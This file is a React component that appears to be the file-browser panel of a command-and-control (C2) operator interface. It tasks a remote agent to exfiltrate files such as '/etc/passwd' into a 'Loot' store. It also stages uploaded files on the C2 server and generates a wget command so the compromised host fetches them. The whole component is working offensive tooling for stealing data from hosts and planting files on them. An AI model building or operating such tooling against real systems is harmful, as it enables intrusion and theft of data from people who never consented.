import React, { useState } from 'react';
import { Download, Upload, Clipboard } from 'lucide-react';
import api from '../api/client';

const FileBrowser = ({ agentId, onCommand }) => {
    const [downloadPath, setDownloadPath] = useState('');
    const [uploadFile, setUploadFile] = useState(null);
    const [remoteDest, setRemoteDest] = useState('/tmp/');
    const [generatedCmd, setGeneratedCmd] = useState('');

    const handleDownloadRequest = () => {
        if (!downloadPath) return;

        onCommand(`download ${downloadPath}`);
        setDownloadPath('');
        alert(`Tasked agent to exfiltrate: ${downloadPath}. Check Loot.`);
    };

    const handleFileUpload = async () => {
        if (!uploadFile) return;


        const formData = new FormData();
        formData.append('agent_id', agentId);
        formData.append('file', uploadFile);

        try {
            const res = await api.post('/loot/', formData, {
                headers: { 'Content-Type': 'multipart/form-data' }
            });







            const lootId = res.data.id;
            const filename = res.data.filename;






            const baseUrl = api.defaults.baseURL || 'http://127.0.0.1:8000';
            const fileUrl = `${baseUrl}/loot/${lootId}/download`;


            const dest = remoteDest.endsWith('/') ? `${remoteDest}${filename}` : remoteDest;
            const cmd = `wget ${fileUrl} ${dest}`;


            onCommand(cmd);
            setGeneratedCmd(cmd);
            alert(`File staged. Tasked agent to download to: ${dest}`);

        } catch (err) {
            console.error(err);
            alert("Stage upload failed.");
        }
    };

    return (
        <div className="p-6 grid grid-cols-1 md:grid-cols-2 gap-8 text-white">

            <div className="bg-gray-900 border border-gray-800 rounded-xl p-6 shadow-lg">
                <div className="flex items-center gap-3 mb-6 text-accent-secondary">
                    <Download size={24} />
                    <h3 className="text-xl font-bold">REMOTE DOWNLOAD</h3>
                </div>
                <p className="text-sm text-gray-400 mb-4">
                    Pull a file from the agent's filesystem to the C2 server (Loot).
                </p>
                <div className="space-y-4">
                    <div>
                        <label className="block text-xs font-bold text-gray-500 uppercase mb-1">Remote File Path</label>
                        <input
                            type="text"
                            value={downloadPath}
                            onChange={(e) => setDownloadPath(e.target.value)}
                            className="w-full bg-gray-950 border border-gray-700 rounded p-2 text-white font-mono text-sm focus:border-accent-secondary outline-none"
                            placeholder="/etc/passwd"
                        />
                    </div>
                    <button
                        onClick={handleDownloadRequest}
                        className="w-full bg-accent-secondary/10 hover:bg-accent-secondary/20 text-accent-secondary border border-accent-secondary/50 font-bold py-2 rounded transition-colors"
                    >
                        FETCH FILE
                    </button>
                </div>
            </div>

            {/* Upload Section */}
            <div className="bg-gray-900 border border-gray-800 rounded-xl p-6 shadow-lg">
                <div className="flex items-center gap-3 mb-6 text-accent-primary">
                    <Upload size={24} />
                    <h3 className="text-xl font-bold">REMOTE UPLOAD</h3>
                </div>
                <p className="text-sm text-gray-400 mb-4">
                    Stage a file on C2 and generate a command to pull it to the agent.
                </p>
                <div className="space-y-4">
                    <div>
                        <label className="block text-xs font-bold text-gray-500 uppercase mb-1">Select File</label>
                        <input
                            type="file"
                            onChange={(e) => setUploadFile(e.target.files[0])}
                            className="w-full text-sm text-gray-400 file:mr-4 file:py-2 file:px-4 file:rounded file:border-0 file:text-sm file:font-semibold file:bg-accent-primary file:text-white hover:file:bg-accent-primary/80"
                        />
                    </div>
                    <div>
                        <label className="block text-xs font-bold text-gray-500 uppercase mb-1">Remote Destination</label>
                        <input
                            type="text"
                            value={remoteDest}
                            onChange={(e) => setRemoteDest(e.target.value)}
                            className="w-full bg-gray-950 border border-gray-700 rounded p-2 text-white font-mono text-sm focus:border-accent-primary outline-none"
                            placeholder="/tmp/"
                        />
                    </div>
                    <button
                        onClick={handleFileUpload}
                        disabled={!uploadFile}
                        className="w-full bg-accent-primary/10 hover:bg-accent-primary/20 text-accent-primary border border-accent-primary/50 font-bold py-2 rounded transition-colors disabled:opacity-50 disabled:cursor-not-allowed"
                    >
                        STAGE & UPLOAD
                    </button>

                    {generatedCmd && (
                        <div className="mt-4 p-3 bg-black rounded border border-gray-700 relative group">
                            <div className="text-xs text-gray-500 mb-1">Generated Command:</div>
                            <div className="font-mono text-green-400 text-xs break-all pr-8">
                                {generatedCmd}
                            </div>
                            <button
                                onClick={() => {
                                    navigator.clipboard.writeText(generatedCmd);
                                    alert("Copied!");
                                }}
                                className="absolute top-2 right-2 text-gray-500 hover:text-white"
                            >
                                <Clipboard size={14} />
                            </button>
                        </div>
                    )}
                </div>
            </div>
        </div>
    );
};

export default FileBrowser;
